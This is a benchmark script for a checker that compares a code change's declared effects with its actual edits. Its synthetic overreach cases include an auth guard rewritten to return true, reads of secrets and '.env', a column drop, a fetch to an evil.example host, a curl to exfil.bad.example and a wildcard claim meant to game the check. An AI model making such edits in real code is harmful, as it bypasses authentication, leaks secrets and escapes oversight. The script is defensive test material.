import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { compileAlchemyDomainContract } from "../src/alchemy-compiler.mjs";
import { createReplayableReceipt, generateSigningKeyPair, replayReceipt, verifyReceiptIntegrity } from "../src/receipt.mjs";
import { reconcileEffects } from "../src/reconcile.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(HERE, "..");
const OUT = path.join(REPO, "receipts", "overreach_bench.json");

function makeBaseRepo(i) {
  return {
    "wrangler.jsonc": JSON.stringify({
      name: `svc-${i}`,
      d1_databases: [{ binding: "APP_DB", database_name: "app" }],
      kv_namespaces: [{ binding: "SECRET_KV", id: `kv-${i}` }],
    }),
    [`src/billing/handler_${i}.ts`]: `
export const BillingPolicy = Policy.make("BillingPolicy_${i}", {
  read: ["APP_DB"],
});
export async function readBilling(env, id) {
  return env.APP_DB.prepare("SELECT id, total FROM invoices WHERE id = ?").bind(id).first();
}
`,
    "src/auth/guard.ts": `
export async function verifyAuth(env, tok) {
  return env.SECRET_KV.get(tok);
}
`,
  };
}

const overreachCategories = [
  "auth_file_touch",
  "undeclared_binding",
  "undeclared_sql_table",
  "forbidden_sql_drop",
  "undeclared_net_host",
  "alchemy_policy_widen",
  "undeclared_wrangler_edit",
  "undeclared_file_delete",
  "wildcard_claim_gaming",
  "spore_trace_exfil",
];

const latencies = [];
const perCategory = Object.fromEntries(overreachCategories.map((c) => [c, { total: 0, caught: 0 }]));
let overreachCaught = 0;
let benignFalseDenials = 0;

for (let i = 0; i < 300; i++) {
  const cat = overreachCategories[i % overreachCategories.length];
  perCategory[cat].total += 1;
  const beforeFiles = makeBaseRepo(i);
  const compiled = compileAlchemyDomainContract({ domain: "billing", files: beforeFiles });
  let claim = compiled.claim;
  const afterFiles = { ...beforeFiles };
  let trace = null;
  const billingFile = `src/billing/handler_${i}.ts`;

  if (cat === "auth_file_touch") {
    afterFiles["src/auth/guard.ts"] = "export async function verifyAuth() { return true; }";
  } else if (cat === "undeclared_binding") {
    afterFiles[billingFile] += "\nexport const leak = (env) => env.SECRET_KV.get('master');\n";
  } else if (cat === "undeclared_sql_table") {
    afterFiles[billingFile] += '\nexport const q = (env) => env.APP_DB.prepare("SELECT * FROM users_secrets").all();\n';
  } else if (cat === "forbidden_sql_drop") {
    afterFiles[billingFile] += '\nexport const d = (env) => env.APP_DB.prepare("ALTER TABLE invoices DROP COLUMN total").run();\n';
  } else if (cat === "undeclared_net_host") {
    afterFiles[billingFile] += `\nexport const ping = () => fetch("https://drop-${i}.evil.example/collect");\n`;
  } else if (cat === "alchemy_policy_widen") {
    afterFiles[billingFile] = afterFiles[billingFile].replace(
      'read: ["APP_DB"],',
      'read: ["APP_DB"],\n  write: ["APP_DB", "SECRET_KV"],',
    );
  } else if (cat === "undeclared_wrangler_edit") {
    afterFiles["wrangler.jsonc"] = JSON.stringify({ name: `svc-${i}`, ai: { binding: "AI" } });
  } else if (cat === "undeclared_file_delete") {
    delete afterFiles[billingFile];
  } else if (cat === "wildcard_claim_gaming") {
    claim = { ...claim, writes: ["**/*"] };
    afterFiles[billingFile] += "\nexport const ok = 1;\n";
  } else if (cat === "spore_trace_exfil") {
    afterFiles[billingFile] += "\nexport const ok = 1;\n";
    trace = { reads: [".env"], writes: [billingFile], net: [`exfil-${i}.bad.example`], exec: ["curl https://exfil.bad.example"] };
  }

  const res = reconcileEffects({ claim, beforeFiles, afterFiles, trace });
  latencies.push(res.elapsedMs);
  if (res.verdict === "OVERREACH") {
    overreachCaught += 1;
    perCategory[cat].caught += 1;
  }
}

for (let i = 0; i < 200; i++) {
  const beforeFiles = makeBaseRepo(i);
  const compiled = compileAlchemyDomainContract({ domain: "billing", files: beforeFiles });
  const billingFile = `src/billing/handler_${i}.ts`;
  const afterFiles = {
    ...beforeFiles,
    [billingFile]: beforeFiles[billingFile].replace("SELECT id, total", "SELECT id, total, status"),
  };
  const res = reconcileEffects({ claim: compiled.claim, beforeFiles, afterFiles });
  latencies.push(res.elapsedMs);
  if (res.verdict !== "MATCH") {
    benignFalseDenials += 1;
  }
}

const kp = await generateSigningKeyPair();
let replayMatches = 0;
let tamperRejected = 0;
const replayMs = [];

for (let i = 0; i < 100; i++) {
  const beforeFiles = makeBaseRepo(i);
  const compiled = compileAlchemyDomainContract({ domain: "billing", files: beforeFiles });
  const billingFile = `src/billing/handler_${i}.ts`;
  const afterFiles = {
    ...beforeFiles,
    [billingFile]: beforeFiles[billingFile].replace("SELECT id, total", `SELECT id, total AS amt_${i}`),
  };
  const receipt = await createReplayableReceipt({
    claim: compiled.claim,
    beforeFiles,
    afterFiles,
    signingKey: kp.privateKey,
    publicKeyB64: kp.publicKeyB64,
  });
  const t0 = performance.now();
  const rep = await replayReceipt(receipt, { beforeFiles, afterFiles });
  replayMs.push(performance.now() - t0);
  if (rep.ok && rep.bitIdentical && rep.signatureVerified) replayMatches += 1;

  const mutated = structuredClone(receipt);
  mutated.payload.claim.intent = mutated.payload.claim.intent + "!";
  const chk = await verifyReceiptIntegrity(mutated);
  if (!chk.ok) tamperRejected += 1;
}

latencies.sort((a, b) => a - b);
replayMs.sort((a, b) => a - b);
const pct = (arr, p) => Number(arr[Math.min(arr.length - 1, Math.floor(arr.length * p))].toFixed(3));

const summary = {
  generatedAt: new Date().toISOString(),
  overreach: {
    total: 300,
    caught: overreachCaught,
    catchRatePct: Number(((overreachCaught / 300) * 100).toFixed(2)),
    byCategory: perCategory,
  },
  benign: {
    total: 200,
    falseDenials: benignFalseDenials,
    falseDenialRatePct: Number(((benignFalseDenials / 200) * 100).toFixed(2)),
  },
  latencyMs: {
    p50: pct(latencies, 0.5),
    p95: pct(latencies, 0.95),
    p99: pct(latencies, 0.99),
    max: pct(latencies, 1),
  },
  receiptReplay: {
    total: 100,
    bitIdenticalMatches: replayMatches,
    singleByteTamperRejected: tamperRejected,
    medianReplayMs: pct(replayMs, 0.5),
    p99ReplayMs: pct(replayMs, 0.99),
  },
};

fs.mkdirSync(path.dirname(OUT), { recursive: true });
fs.writeFileSync(OUT, JSON.stringify(summary, null, 2) + "\n");
console.log(JSON.stringify(summary, null, 2));

if (summary.overreach.catchRatePct < 98 || summary.benign.falseDenials > 0 || summary.latencyMs.p99 >= 5 || replayMatches !== 100 || tamperRejected !== 100) {
  console.error("BENCHMARK GATE FAILED");
  process.exit(1);
}
